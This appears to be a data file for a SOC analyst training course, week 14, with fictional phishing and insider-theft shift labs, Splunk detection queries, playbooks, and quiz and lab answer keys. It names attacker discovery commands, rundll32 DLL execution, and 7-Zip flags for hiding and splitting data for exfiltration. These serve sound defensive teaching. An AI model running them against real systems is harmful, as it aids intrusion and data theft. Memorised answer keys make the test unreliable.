window.SOC_addTechniques([
  { id: 'T1686', name: 'T1686 Disable or Modify System Firewall' },
  { id: 'T1686.001', name: 'T1686.001 Disable or Modify System Firewall: Cloud Firewall' },
  { id: 'T1059.007', name: 'T1059.007 Command and Scripting Interpreter: JavaScript' },
  { id: 'T1204.001', name: 'T1204.001 User Execution: Malicious Link' },
  { id: 'T1218.011', name: 'T1218.011 System Binary Proxy Execution: Rundll32' },
  { id: 'T1547.001', name: 'T1547.001 Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder' },
  { id: 'T1071.001', name: 'T1071.001 Application Layer Protocol: Web Protocols' },
  { id: 'T1087.002', name: 'T1087.002 Account Discovery: Domain Account' },
  { id: 'T1033', name: 'T1033 System Owner/User Discovery' },
  { id: 'T1018', name: 'T1018 Remote System Discovery' },
  { id: 'T1135', name: 'T1135 Network Share Discovery' },
  { id: 'T1052.001', name: 'T1052.001 Exfiltration Over Physical Medium: Exfiltration over USB' },
  { id: 'T1039', name: 'T1039 Data from Network Shared Drive' },
  { id: 'T1074.001', name: 'T1074.001 Data Staged: Local Data Staging' },
  { id: 'T1560.001', name: 'T1560.001 Archive Collected Data: Archive via Utility' },
  { id: 'T1070.004', name: 'T1070.004 Indicator Removal: File Deletion' },
  { id: 'T1213.002', name: 'T1213.002 Data from Information Repositories: Sharepoint' },
  { id: 'T1485', name: 'T1485 Data Destruction' },
  { id: 'T1105', name: 'T1105 Ingress Tool Transfer' },
  { id: 'T1136.001', name: 'T1136.001 Create Account: Local Account' },
  { id: 'T1046', name: 'T1046 Network Service Discovery' },
  { id: 'T1133', name: 'T1133 External Remote Services' },
  { id: 'T1552.001', name: 'T1552.001 Unsecured Credentials: Credentials In Files' },
  { id: 'T1595.002', name: 'T1595.002 Active Scanning: Vulnerability Scanning' },
  { id: 'T1499.002', name: 'T1499.002 Endpoint Denial of Service: Service Exhaustion Flood' },
  { id: 'T1498', name: 'T1498 Network Denial of Service' },
  { id: 'T1550.001', name: 'T1550.001 Use Alternate Authentication Material: Application Access Token' },
  { id: 'T1566', name: 'T1566 Phishing' },
  { id: 'T1078.002', name: 'T1078.002 Valid Accounts: Domain Accounts' },
  { id: 'T1078.004', name: 'T1078.004 Valid Accounts: Cloud Accounts' },
  { id: 'T1048', name: 'T1048 Exfiltration Over Alternative Protocol' },
  { id: 'T1110', name: 'T1110 Brute Force' },
  { id: 'T1110.001', name: 'T1110.001 Brute Force: Password Guessing' }
]);

window.SOC_WEEKS.push({
  n: 14,
  status: 'ready',
  title: 'Capstone I: SOC shifts',
  goal: 'Run Kestrel\'s SOC as a team for four live shifts with surprise attacks.',
  objectives: ['All'],
  tools: ['SOC Console', 'Kestrel Search', 'Kestrel EDR', 'Kestrel Header Analyzer', 'Kestrel Identity Admin', 'Kestrel Vulnerability Scanner', 'Kestrel Packet Analyzer'],
  deliverable: 'Best tickets + shift-lead report',
  days: [
    {
      n: 1,
      title: 'Shift 1: phishing wave',
      summary: 'A commodity phishing wave; one host starts beaconing.',
      learn: { html: `
<p>This week you stop doing exercises and start working shifts. Each day is one Kestrel day shift, 07:00 to 15:30. You read the handoff from the night shift, get a short briefing on what is happening at the company, then work a live queue in the SOC Console. The queue holds the normal mix: noise, authorized activity that trips detections, and somewhere in it, one real incident. Your job is the same one you will have in your first SOC job: find the incident, connect the alerts that belong to it, and hand Tier 2 a clean, evidence-backed picture.</p>
<p>A real day shift is staffed by a team with set roles: queue analysts, a shift lead and a scribe. On the site you play every role yourself. You triage each alert, then step back as shift lead and answer the questions a shift lead must answer: which host was first, which alerts are one incident, how far did it spread, what happens next.</p>

<h4>Clocks this week</h4>
<p>Daylight saving time started on 2027-03-14, so Kansas City is now on <strong>CDT, UTC-5</strong>, not CST. Alert times in the console are CDT. Proxy, cloud and appliance logs are usually in UTC. Subtract 5 hours to get CDT: 14:05 UTC is 09:05 CDT. Write every time in your tickets with its zone. Most timeline mistakes in real incidents come from mixing zones, and the five-hour gap is now one hour different from what you used all winter.</p>

<h4>Shift handoff from the night shift</h4>
<p>Kestrel uses a hybrid SOC: an MDR provider watches nights and weekends, and Kestrel's own analysts work business hours. The handoff note is the first thing you read. It tells you what is open, what changed overnight and what to expect.</p>
<pre class="data">SHIFT HANDOFF   MDR night shift to Kestrel day shift   Mon 2027-04-12 07:00 CDT
Open incidents:     none (P1/P2 queue is empty)
Carried over:       2 x P4 DLP tuning tickets (pattern rules, no checksum validation)
Changes overnight:  Email gateway vendor pushed a URL-protection policy update at 02:00
Expect today:       Sales team at Pump Expo Chicago Apr 11-14 (unfamiliar-location sign-ins)
                    Finance AP quarter close: heavy carrier and freight invoice email
On call:            Tier 2 lead Marcus Chen (to 17:00), SOC manager Dana Whitfield
Notes:              Nothing suspicious overnight. Proxy URL categories updated hourly.</pre>
<p>Read a handoff like an analyst, not like a reader. Two lines here matter. First, Finance is expecting freight email, so a freight-themed lure will look normal to them. Attackers time lures to business events, and quarter close is a favorite. Second, the proxy updates URL categories hourly. A brand-new malicious domain can be "uncategorized" and allowed for up to an hour before the category feed catches up. That gap is where today's incident lives.</p>

<h4>What is going on at Kestrel</h4>
<ul>
<li><strong>Quarter close in Finance.</strong> Accounts payable is processing a backlog of carrier invoices. Users are clicking freight and shipping links all day as part of their job.</li>
<li><strong>Trade show travel.</strong> About a dozen sales staff are in Chicago. Expect sign-ins from hotel and convention networks.</li>
<li><strong>Detection content.</strong> Detection engineering deployed a new Splunk analytic last week that looks for <em>beaconing</em>: regular, automated outbound connections. It is untuned, so expect it to flag some legitimate software too.</li>
</ul>

<h4>Shift SOPs that apply today</h4>
<p><strong>Queue order.</strong> Work by severity first, then by age. A tool's severity label is a starting point, not your answer. Re-rate every alert against the Kestrel standard (P1 15 minutes, P2 1 hour, P3 4 hours, P4 next business day).</p>
<p><strong>Parent and child tickets.</strong> When several alerts describe one incident, the first confirmed alert becomes the <em>parent</em> ticket (the incident). Every related alert becomes a <em>child</em> linked to it. Children are still triaged on their own evidence. An alert that shows the attacker acting on a Kestrel system takes the incident's severity and goes to the incident owner. An alert that is only a side effect with no impact, such as a user reporting the email or a blocked click, is closed by Tier 1 at its own severity and linked to the parent.</p>
<p><strong>Escalation.</strong> Any P1 or P2, any confirmed compromise of a host or account, anything touching a privileged account, a domain controller or OT, and any sign of data leaving: escalate to Tier 2 (Marcus Chen today) with your evidence.</p>
<p><strong>Tuning notes.</strong> Every false positive or benign true positive you close should carry a one-line tuning suggestion. A good suggestion is narrow: exclude this destination for this process on this host, not "turn the rule off".</p>

<h4>The phishing playbook (Kestrel PB-02)</h4>
<table>
<tr><th>Phase</th><th>Questions to answer</th><th>Where the answer lives</th></tr>
<tr><td>Scope the message</td><td>Who received it? Same sender, subject, URL or attachment hash?</td><td>Email gateway message trace</td></tr>
<tr><td>Find the clickers</td><td>Who clicked? Was the download allowed or blocked?</td><td>URL click tracking, web proxy</td></tr>
<tr><td>Find execution</td><td>Did anything run? What did it drop, persist and contact?</td><td>EDR process tree, file and registry events</td></tr>
<tr><td>Contain</td><td>Purge the message, block sender, domain and URL, isolate any host with execution</td><td>Gateway, proxy, EDR (isolation needs Tier 2 approval)</td></tr>
<tr><td>Check spread</td><td>Did any other host contact the same infrastructure? Any discovery or lateral movement?</td><td>Proxy, DNS, EDR, domain controller logs</td></tr>
<tr><td>Recover and report</td><td>Reimage, reset credentials used on the host, notify users, close with lessons learned</td><td>Tier 2 and IT operations</td></tr>
</table>
<p>The phases are not optional. Many real phishing tickets are closed after the purge, while one host quietly beacons for weeks because nobody checked who clicked.</p>

<h4>Communication expectations</h4>
<ul>
<li><strong>Tier 2 hand-off:</strong> post in the SOC channel, tag the on-call lead, link the parent ticket. Do not escalate by email only.</li>
<li><strong>Status updates:</strong> P1 every 30 minutes, P2 every hour, on the parent ticket. Use the format below.</li>
<li><strong>Write facts, not guesses.</strong> "Host contacted cdn-telemetry.test every 300 seconds since 08:34 CDT" is useful. "Looks like an APT" is not.</li>
<li><strong>Users:</strong> Tier 1 does not tell a user their machine is compromised. Tier 2 and IT coordinate that conversation.</li>
</ul>
<pre class="data">[P2] INC-2027-0412-01  Phishing to malware execution, one Finance workstation
Status:        Investigating (containment requested)
Known:         &lt;facts with times in CDT and alert IDs&gt;
Doing now:     &lt;the next actions and who owns them&gt;
Need:          &lt;approvals or help required&gt;
Next update:   &lt;time CDT&gt;</pre>

<h4>Technique refresher for today</h4>
<p><strong>T1566.002 Spearphishing Link and T1204.001 Malicious Link.</strong> The email carries a link, not an attachment, so the gateway's attachment sandbox never sees the payload. The link often serves a ZIP archive. Note that SPF and DKIM can both <em>pass</em>: they prove the message came from the sending domain, and the attacker owns that domain. A domain registered three days ago that passes authentication is still a three-day-old domain.</p>
<p><strong>T1059.007 JavaScript.</strong> A <code>.js</code> file double-clicked on Windows runs in <code>wscript.exe</code> (Windows Script Host), not a browser. When a user opens a file inside a ZIP from Explorer, Windows extracts it to a folder such as <code>%TEMP%\\Temp1_name.zip\\</code>, which is why that path appears in process trees. <code>wscript.exe</code> launching hidden PowerShell is almost never legitimate in an office.</p>
<p><strong>T1218.011 Rundll32 and T1547.001 Run keys.</strong> Loaders often drop a DLL in the user's <code>AppData</code> and run it with <code>rundll32.exe path,ExportName</code>, so the running process is a signed Microsoft binary. Persistence is commonly a value under <code>HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run</code>. On servers and engineering hosts Sysmon records the registry write as event ID 13 and process creation as event ID 1. On Finance workstations the EDR records the same facts.</p>
<p><strong>T1071.001 Web Protocols (beaconing).</strong> Malware checks in with its command-and-control (C2) server on a schedule. Signs of a beacon: many connections to one destination, a regular gap between them, small and nearly constant byte counts, and a destination that is new to the company. <em>Jitter</em> is random variation the attacker adds to the gap to look less regular. A low standard deviation relative to the average gap is the tell.</p>
<p>Kestrel workstations browse through an explicit web proxy. That has a consequence: the Zeek sensor at the internet edge sees the proxy's address as the source, not the workstation's. To attribute a beacon to a host, use the proxy log. HTTPS through an explicit proxy appears as a <code>CONNECT</code> request for each new tunnel, so Kestrel's analytic looks at those:</p>
<pre class="data">index=proxy action=allowed method=CONNECT
| sort 0 _time
| streamstats current=f last(_time) AS prev BY src_ip dest_host
| eval gap=_time-prev
| stats count avg(gap) AS avg_gap stdev(gap) AS jitter BY src_ip dest_host
| where count&gt;10 AND jitter&lt;0.2*avg_gap</pre>
<p>Legitimate software beacons too: license checks, update agents, backup software, EDR heartbeats. Regularity alone is not malice. Ask what process makes the connection, whether the destination is known and owned by a vendor you pay, and how long it has been happening.</p>
<p><strong>Discovery after execution.</strong> When a loader is followed by commands such as <code>whoami /all</code> (T1033), <code>net group "Domain Admins" /domain</code> (T1087.002), <code>nltest /dclist:</code> (T1018) and <code>net view</code> (T1135), someone is preparing to move. That raises urgency but, on its own, not severity beyond "confirmed malware on one host" unless a privileged account is involved.</p>
<div class="callout"><strong>Analyst tip:</strong> Before you open the first alert, skim the whole queue. Five alerts naming the same host or the same domain are one story. Reading them in time order is faster than working them one by one in isolation.</div>
<div class="callout"><strong>Exam tip:</strong> CySA+ questions about phishing often ask for the FIRST or BEST next step after a user clicks. If execution is confirmed, containment of the host comes before cleanup of the mailbox, because the mailbox is no longer where the damage is.</div>
` },
      lab: {
        title: 'Shift 1 queue: 10 alerts, one incident',
        intro: `<p>Monday 2027-04-12, day shift. The queue holds 10 alerts (KST-14001 to KST-14010). Most tickets have <strong>Investigate</strong> buttons that open their evidence in Kestrel Header Analyzer, Kestrel Search or Kestrel EDR. Work the evidence in the tools, triage the queue, and answer the shift-lead questions as you go.</p>
<p>The web proxy log for the whole shift (1,789 requests, 12:00 to 20:30 UTC) is in Kestrel Search as <code>index=proxy</code>. Proxy and EDR times are <strong>UTC</strong>; the console is in CDT (UTC-5). Kestrel EDR opens at 10:10 CDT, when Tier 2 approved containment of the phishing incident.</p>`,
        steps: [
          { text: 'Read the handoff, then skim all 10 alerts in the w14-shift1 queue and group them by host, user and domain before triaging any.', min: 4 },
          { text: 'Open the FedFreight messages in Kestrel Header Analyzer. Read message A bottom-up, then compare it with dlang\'s copy (B) and a real carrier email (C). Answer tasks 1 and 2.', min: 6 },
          { text: 'In Kestrel Search, scope the clicks: who requested fedfreight-notices.example, which request was allowed, when, and from which address. Answer tasks 3 and 4.', min: 8 },
          { text: 'Run the beacon analytic from the briefing over the proxy log, then count the connections to the C2 domain. Answer tasks 6 and 7.', min: 10 },
          { text: 'In Kestrel EDR, find the host with the source IP of the allowed download (task 5). Walk its process tree on the Storyline tab from explorer.exe down, open the loader\'s folder (Files and registry) and the Persistence tab, and compare the two other Finance hosts and KST-BKP-01. Answer tasks 8 and 9. Isolate (Disconnect from network) only the host Tier 2 approved.', min: 12 },
          { text: 'Triage all 10 alerts in the SOC Console: disposition, Kestrel severity, ATT&CK technique, escalation decision, and an analyst note that names the parent ticket and the tool evidence you relied on.', min: 35 },
          { text: 'As shift lead, answer task 10.', min: 2 }
        ],
        console: 'w14-shift1',
        tools: [
          { id: 'mailhdr', scenario: 'w14-shift1-fedfreight', label: 'Open the FedFreight messages in Kestrel Header Analyzer' },
          { id: 'edr', scenario: 'w14-shift1-ofx', label: 'Open the Finance hosts in Kestrel EDR' }
        ],
        search: { datasets: ['w14-kst-proxy-2027-04-12'], query: 'index=proxy dest_host="fedfreight-notices.example" | table _time, src_ip, user, method, url, status, action', earliest: '04/12/2027:00:00:00', latest: '04/13/2027:00:00:00' },
        data: `<h4>Message trace summary (email gateway, CDT)</h4>
<table>
<tr><th>Field</th><th>Value</th></tr>
<tr><td>Sender</td><td>notices@fedfreight-notices.example ("FedFreight Notices")</td></tr>
<tr><td>Subject</td><td>Freight delivery exception - BOL 44721 - action required</td></tr>
<tr><td>Delivered</td><td>08:02 to 08:09 CDT, 23 recipients (Finance 9, Purchasing 8, Plant 1 shipping 6)</td></tr>
<tr><td>Reported by users</td><td>1 (dlang, 08:49 CDT)</td></tr>
</table>`,
        tasks: [
          { q: 'Header Analyzer, message A: what IP address did the server that handed the message to Kestrel\'s gateway connect from?', accept: ['192.0.2.149'], hint: 'Read the Received headers bottom-up and find the first hop written by mx1.kestrelmfg.example.', explain: 'mx1.kestrelmfg.example received message A from mail.fedfreight-notices.example [192.0.2.149]. SPF passes only because the attacker\'s own domain lists that IP. dlang\'s copy (message B) came from the same server, which is how you tie a reported copy to the campaign.' },
          { q: 'Header Analyzer, message A: if pgibson had replied, to which domain would the reply have gone?', accept: ['fedfreight-claims.test', 'billing@fedfreight-claims.test'], hint: 'Compare the From, Reply-To and Return-Path domains.', explain: 'Reply-To is billing@fedfreight-claims.test, a second attacker domain that differs from the From domain. It goes on the block list with fedfreight-notices.example and cdn-telemetry.test.' },
          { q: 'Kestrel Search: how many distinct users requested any URL on fedfreight-notices.example, whether allowed or blocked?', accept: ['4', 'four'], hint: 'index=proxy dest_host="fedfreight-notices.example" | stats dc(user), then list them with values(user).', explain: 'pgibson (allowed at 13:31 UTC), then rwhite, jcarter and dfrye, all blocked after the domain was recategorized as newly registered at 13:44 UTC. Four clickers, one download.' },
          { q: 'At what time in CDT was the malicious ZIP downloaded? (HH:MM)', accept: ['08:31', '8:31', '08:31 cdt', '8:31 cdt', '08:31:09', '8:31:09', '8:31 am', '08:31 am'], hint: 'Find the allowed request for BOL_44721.zip. The proxy is in UTC; CDT is UTC-5.', explain: '13:31:09 UTC minus 5 hours is 08:31:09 CDT, matching the click time in the KST-14001 pivots.' },
          { q: 'Which host (name) made the allowed ZIP download?', accept: ['KST-FIN-WS-022', 'kst-fin-ws-022.corp.kestrelmfg.example'], hint: 'Take the src_ip of the allowed download from the proxy log and find the host with that IP on the Sentinels page of Kestrel EDR.', explain: 'The download came from 10.10.20.83, which EDR lists as KST-FIN-WS-022 (pgibson). The proxy names the user; the EDR inventory names the machine. You need both for the ticket.' },
          { q: 'Run the beacon analytic from the briefing over the proxy log. Besides cdn-telemetry.test, which destination does it return?', accept: ['license.backupvendor.example', 'license.backupvendor.example:443'], hint: 'Paste the analytic into Kestrel Search with the time range set to Monday.', explain: 'KST-BKP-01 (10.20.6.10) reaches license.backupvendor.example every 900 seconds with less than a second of jitter: the vendor license check behind KST-14008. It is more regular than the real beacon, which is why regularity alone is never the verdict.' },
          { q: 'How many CONNECT requests to the C2 domain does the proxy log hold?', accept: ['22', 'twenty-two', 'twenty two'], hint: 'index=proxy dest_host="cdn-telemetry.test" method=CONNECT | stats count min(_time) max(_time)', explain: '22, from 13:34:20 to 15:19 UTC (08:34 to 10:19 CDT). They stop when the host was isolated at 10:22 CDT. KST-14004 counted 19 because its window closed at 10:04 CDT.' },
          { q: 'Kestrel EDR: besides ofxsync.dll, what file did the loader write into its folder under AppData\\Roaming?', accept: ['ofxsync.dat', 'C:\\Users\\pgibson\\AppData\\Roaming\\Ofx\\ofxsync.dat', 'Ofx\\ofxsync.dat'], hint: 'Search type:file host:KST-FIN-WS-022 path:*Ofx*, or run dir on the folder in Remote Shell.', explain: 'rundll32.exe (PID 7712) wrote ofxsync.dat 18 seconds after it started, most likely the loader\'s configuration. It belongs in the triage collection and the IOC list next to the DLL hash.' },
          { q: 'Kestrel EDR: how many cmd.exe processes did the loader (rundll32.exe, PID 7712) start?', accept: ['6', 'six'], hint: 'Expand PID 7712 on the Storyline tab, or search type:process host:KST-FIN-WS-022 image:cmd.exe.', explain: 'Six. The four discovery commands from KST-14010 (whoami, net group, nltest, net view) ran at 09:38 CDT; ipconfig /all and systeminfo followed at 10:02 CDT, after the alert fired. An alert shows what one rule saw; the process tree shows everything.' },
          { q: 'How many of the 10 alerts in the queue belong to the phishing incident (parent plus children)?', accept: ['7', 'seven'], hint: 'Include the campaign, the user report and the blocked clicks. Exclude anything with a different user, host and cause.', explain: 'KST-14001, 14002, 14003, 14004, 14006, 14007 and 14010 are one incident. KST-14005 (travel sign-in), 14008 (backup license check) and 14009 (part numbers in a PO) are unrelated.' }
        ]
      },
      check: { questions: [
        { q: 'A beaconing analytic reports 19 connections from one workstation to a domain first seen today, a median gap of 300 seconds, a standard deviation of 11 seconds and nearly identical byte counts. Which characteristic BEST separates this from a user browsing a website?', options: ['Every connection uses TCP port 443, the standard port for HTTPS', 'The sessions are TLS-encrypted, so the content cannot be inspected', 'The gap between connections is regular with low variation', 'The workstation belongs to Finance, a department attackers often target'], answer: 2, explain: 'Humans browse in bursts; malware checks in on a schedule. Low jitter relative to the average gap, plus constant small sizes and a new destination, is the beacon signature. Port 443 and encryption describe almost all web traffic.' },
        { q: 'A phishing email from a domain registered three days ago passed SPF and DKIM. What does this tell the analyst?', options: ['The message is legitimate, because SPF and DKIM both passed for the sender', 'The attacker owns the sending domain; authentication proves origin, not intent', 'The email gateway is misconfigured, since new domains should fail SPF checks', 'The sending domain has DMARC set to reject, which proves the sender is trusted'], answer: 1, explain: 'SPF and DKIM only prove the message came from infrastructure authorized by the sending domain. An attacker who registers their own domain can pass both. Domain age and reputation still matter.' },
        { q: 'One user downloaded and ran a malicious script from a phishing link. EDR shows a beacon to a new domain. What should the analyst do FIRST?', options: ['Request isolation of the host through Tier 2', 'Purge the email from all 23 mailboxes before anyone else clicks', 'Reset the passwords of all 23 recipients right away', 'Reimage the host immediately to remove the payload'], answer: 0, explain: 'Execution and active C2 make the host the place where damage is happening, so containing it comes first. Purging the message still matters, but no one else has run the payload. Reimaging before evidence is collected destroys the information Tier 2 needs.' },
        { q: 'Which phishing playbook step depends MOST on the email gateway message trace?', options: ['Finding execution of the payload on endpoints', 'Identifying every recipient of the same message', 'Identifying the C2 infrastructure the payload contacts', 'Recovering and reimaging the infected workstation'], answer: 1, explain: 'Message trace shows who received the same sender, subject, URL or attachment. Clicks come from URL tracking and the proxy; execution comes from EDR.' },
        { q: 'Six minutes after a phishing incident is opened, a second user reports the same email through the Report button. They did not click. How should Tier 1 handle the report?', options: ['Open a new P2 incident for the report so every reported email gets its own owner', 'Escalate it to Tier 2 as a separate case, since a second reporter could mean a new wave', 'Close it as a false positive, because the user did not click and nothing was compromised', 'Link it to the parent as a child, close it at its own severity, thank the reporter'], answer: 3, explain: 'The report is a true positive with no impact. It belongs under the existing parent incident. Treating each report as a new incident floods Tier 2; calling it a false positive is wrong because the email really is phishing.' },
        { q: 'EDR shows rundll32.exe C:\\Users\\pgibson\\AppData\\Roaming\\Ofx\\ofxsync.dll,DllRegisterServer launched by PowerShell. Which ATT&CK technique BEST describes this step?', options: ['T1218.011 System Binary Proxy Execution: Rundll32', 'T1547.001 Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder', 'T1071.001 Application Layer Protocol: Web Protocols', 'T1566.002 Phishing: Spearphishing Link'], answer: 0, explain: 'The attacker uses the signed rundll32 binary to run their DLL, which is proxy execution. The Run key is persistence, a separate step.' },
        { q: 'Kestrel workstations use an explicit web proxy. The Zeek sensor at the internet edge logs a beacon to 198.51.100.182. Which source IP will Zeek MOST likely show?', options: ['The workstation\'s own 10.10.20.x internal address', 'The domain controller that resolved the C2 name', 'The proxy\'s address or Kestrel\'s egress address', 'The C2 server\'s address, 198.51.100.182'], answer: 2, explain: 'With an explicit proxy, the proxy opens the outbound connection. The edge sensor sees the proxy or the NAT egress, so the proxy log is what ties the traffic to a workstation and user.' },
        { q: 'Which item is MOST important in a shift handoff note?', options: ['The number of alerts each analyst closed, so the lead can balance workload', 'Open incidents, their owners and next actions, and expected changes', 'A copy of every ticket closed during the shift, with its final disposition', 'The previous shift\'s break schedule and who covered each console'], answer: 1, explain: 'A handoff exists so the next shift can continue work without re-discovering it: what is open, who owns it, what happens next, and what changed.' },
        { q: 'Which line is MOST appropriate in a P2 status update to the SOC manager?', options: ['This is almost certainly a nation-state APT based on the tradecraft, so we should notify law enforcement now', 'KST-FIN-WS-022 has beaconed to cdn-telemetry.test every 300 s since 08:34 CDT; isolation requested at 10:10 CDT', 'Everything is under control; the team is actively working the incident and will send another update when there is news', 'The user should have recognized the phishing email; recommend mandatory retraining before restoring access'], answer: 1, explain: 'Status updates carry facts with times, zones and assets, and say what was done. Attribution guesses, vague reassurance and blame do not help the reader make decisions.' },
        { q: 'The new beacon analytic flags a backup server contacting the backup vendor\'s license server every 900 seconds, from the vendor\'s signed service, for the last 10 months. What is the BEST outcome?', options: ['True positive; escalate, since 900-second regular check-ins match the beacon pattern', 'False negative; the analytic should have flagged this host months ago when it started', 'False positive; disable the beacon analytic until the vendor traffic is allowlisted', 'Benign true positive; request a narrow exclusion for that process, host and destination'], answer: 3, explain: 'The periodic connection really happens and is authorized, so it is a benign true positive. The fix is a narrow exclusion. Turning the analytic off would also hide the real beacon in today\'s queue.' }
      ] },
      submit: {
        prompt: 'Write the parent incident ticket for today\'s phishing incident as if Marcus Chen will pick it up cold. Include: one-sentence summary; disposition and Kestrel severity with the reason; affected hosts and users; evidence, citing alert IDs; a timeline in CDT from delivery to the latest beacon; ATT&CK mapping for each step; the child alerts you linked and the alerts you excluded; actions taken and actions requested (with owner).',
        minWords: 200,
        rubric: [
          'Identifies KST-FIN-WS-022 and pgibson as the only executed host and user, and states that three other clickers were blocked',
          'Timeline is in CDT, correctly converted from the UTC proxy log, and runs from delivery through execution, persistence, discovery and beaconing',
          'Maps each step to a correct ATT&CK technique and links the seven related alerts while excluding the three unrelated ones',
          'Requested actions follow PB-02 in the right order: isolate the host, block the domains, purge the message, then reset credentials and reimage'
        ]
      }
    },
    {
      n: 2,
      title: 'Shift 2: insider',
      summary: 'A departing engineer copies CAD drawings to a personal cloud account.',
      learn: { html: `
<p>Today's incident is not malware. It is a trusted employee with legitimate access moving company data somewhere it should not go. Insider cases use the same skills as any other case (find the events, link them, build a timeline) but they are handled differently. The person is a colleague, the evidence may end up in court, and a careless message can ruin the investigation or someone's reputation. Today you practice doing it carefully.</p>

<h4>Shift handoff from the night shift</h4>
<pre class="data">SHIFT HANDOFF   MDR night shift to Kestrel day shift   Tue 2027-04-13 07:00 CDT
Open incidents:     INC-2027-0412-01 (phishing, KST-FIN-WS-022) - host reimaged 16:40 Mon,
                    pgibson password reset, domains blocked. Tier 2 closing today.
Held for day shift: 1 alert, Mon 21:58 CDT, SharePoint mass download. User is on the
                    departing-employee watchlist. No overnight action taken: watchlist
                    cases need Kestrel approval before any account action.
Changes:            CHG-2316 svc_scan password rotated Mon 16:00 (adm_jsmith)
Expect today:       CHG-2309 Engineering archive cleanup on KST-FS-01, 08:30-09:30
On call:            Tier 2 lead Marcus Chen, SOC manager Dana Whitfield</pre>
<p>Two things should jump out. A held alert on a watchlisted user means the case may already be under way before you sat down. And two changes (a password rotation and a file cleanup) will produce alerts today that look bad and are not. Note the change numbers now so you can close those quickly later.</p>

<h4>What is going on at Kestrel</h4>
<ul>
<li><strong>Departing-employee watchlist.</strong> Alex Novak (<code>anovak</code>), senior design engineer, resigned on Friday 2027-04-09. His last day is 2027-04-23. HR has told Dana Whitfield he is joining a competing pump manufacturer. HR added him to the watchlist on Monday, which raises the risk score of his alerts in the SIEM. It does not mean anyone has decided he did something wrong.</li>
<li><strong>Last week's case.</strong> His desktop KST-ENG-WS-012 was the attacker's foothold in case KST-IR-2027-0406-01, and that attacker used his account. The desktop was cleaned and his password reset on 7 April. Before you treat anything today as his own doing, rule that attacker out: which device, whose MFA method, whether the badge log puts him in the building, and whether last week's indicators (203.0.113.92, 203.0.113.93, gfxsync.exe) appear anywhere.</li>
<li><strong>PumpLine-X.</strong> Engineering is finishing the PX-400 pump line for a third-quarter launch. Its drawings live on <code>\\\\KST-FS-01\\Engineering\\PumpLine-X\\</code> and on the PumpLine-X Engineering SharePoint site. This is some of the most valuable intellectual property Kestrel owns.</li>
<li><strong>Supplier work.</strong> Supplier quality engineers are sending PX-400 casting drawings to an approved supplier portal for a request for quote. That is sanctioned data sharing under contract and NDA.</li>
</ul>

<h4>The insider-risk playbook (Kestrel PB-07)</h4>
<table>
<tr><th>Rule</th><th>Why</th></tr>
<tr><td>Work the case in a <strong>restricted ticket</strong> visible only to Tier 2, the SOC manager and named HR and Legal contacts. Use the case code, not the person's name, in any channel.</td><td>Need to know. Rumors about a colleague are harmful and can expose Kestrel legally.</td></tr>
<tr><td><strong>Do not contact the user</strong>, their manager or their team. Do not lock the account on your own.</td><td>Tipping off the person can lead to deleted evidence. The timing of any account action is an HR and Legal decision.</td></tr>
<tr><td><strong>Preserve evidence</strong> before anything changes: export the file server audit events, CASB and proxy logs, M365 audit records, and request an EDR triage collection. Record hashes, times and who collected what (chain of custody).</td><td>Logs roll over and laptops get wiped at offboarding. Evidence that cannot be shown to be unaltered may not be usable.</td></tr>
<tr><td>Write <strong>observations, not conclusions</strong>: "anovak's account uploaded 9 labeled files to a personal storage account", not "Alex is stealing".</td><td>Tickets can be read in litigation. You see account activity; who sat at the keyboard is for the investigation to establish.</td></tr>
<tr><td>Record <strong>personal files</strong> by name and size only, then stop. Do not open or describe their contents.</td><td>Privacy. A resume or a tax return proves nothing about Kestrel data, and reading it is not your job.</td></tr>
</table>
<p><strong>Severity for insider cases.</strong> Dana Whitfield's standing rule: confirmed movement of Kestrel data by an employee to personal storage or media is <strong>P2</strong> and goes to Tier 2 under PB-07. It becomes <strong>P1</strong> only when regulated data (customer personal data, export-controlled technical data) is involved or there are signs of an outside party working with the insider. A blocked attempt by a watchlisted user is still part of the case, because it shows intent and changes what the investigators look for.</p>

<h4>Communication expectations</h4>
<ul>
<li>Escalate in the restricted case and tag Marcus Chen. Do not post the user's name in the general SOC channel.</li>
<li>Status updates go to the restricted case only, every hour for P2. Dana decides when HR and Legal are briefed and by whom.</li>
<li>Your note should let an investigator answer four questions: what data, how much, where did it go, and when did it start.</li>
</ul>

<h4>Technique refresher: how data leaves</h4>
<p>Insiders follow a recognizable pattern: <em>collect, stage, package, move</em>. Each step leaves different evidence.</p>
<table>
<tr><th>Step</th><th>ATT&amp;CK</th><th>Where you see it</th></tr>
<tr><td>Collect from a file share</td><td>T1039 Data from Network Shared Drive</td><td>Event ID 5145 (detailed file share auditing) or 4663 (object access) on the file server; robocopy or xcopy in EDR</td></tr>
<tr><td>Collect from SharePoint</td><td>T1213.002 Data from Information Repositories: Sharepoint</td><td>M365 unified audit log <code>FileDownloaded</code> events, device and IP details</td></tr>
<tr><td>Stage locally</td><td>T1074.001 Local Data Staging</td><td>A new folder full of copied files in the user profile</td></tr>
<tr><td>Package</td><td>T1560.001 Archive via Utility</td><td>7-Zip, WinRAR or tar command lines (Sysmon event 1)</td></tr>
<tr><td>Clean up</td><td>T1070.004 File Deletion</td><td>Sysmon event 23 (FileDelete) or EDR file events</td></tr>
<tr><td>Move out</td><td>T1052.001 Exfiltration over USB; T1567.002 Exfiltration to Cloud Storage</td><td>Device control logs; CASB and proxy upload logs</td></tr>
</table>
<p><strong>Reading a 7-Zip command line.</strong> <code>7z.exe a</code> adds files to an archive. <code>-t7z</code> sets the format. <code>-p</code> sets a password (with no value, 7-Zip prompts for it). <code>-mhe=on</code> encrypts the archive headers, so even the list of file names inside is hidden without the password. <code>-v1000m</code> splits the archive into 1000 MB volumes named <code>.001</code>, <code>.002</code> and so on, which is useful for slipping under per-file upload limits. A password, header encryption and a misleading name together are a strong signal that someone wants the contents hidden.</p>
<p><strong>Counting what left.</strong> When the archive is encrypted you cannot list its contents from the upload log. Count the files that went <em>into</em> it instead, from the file server audit or the copy command. On the file server:</p>
<pre class="data">index=wineventlog host=KST-FS-01 EventCode=5145 Share_Name="*Engineering" Account_Name=anovak
| stats dc(Relative_Target_Name) AS files_read min(_time) AS first max(_time) AS last</pre>
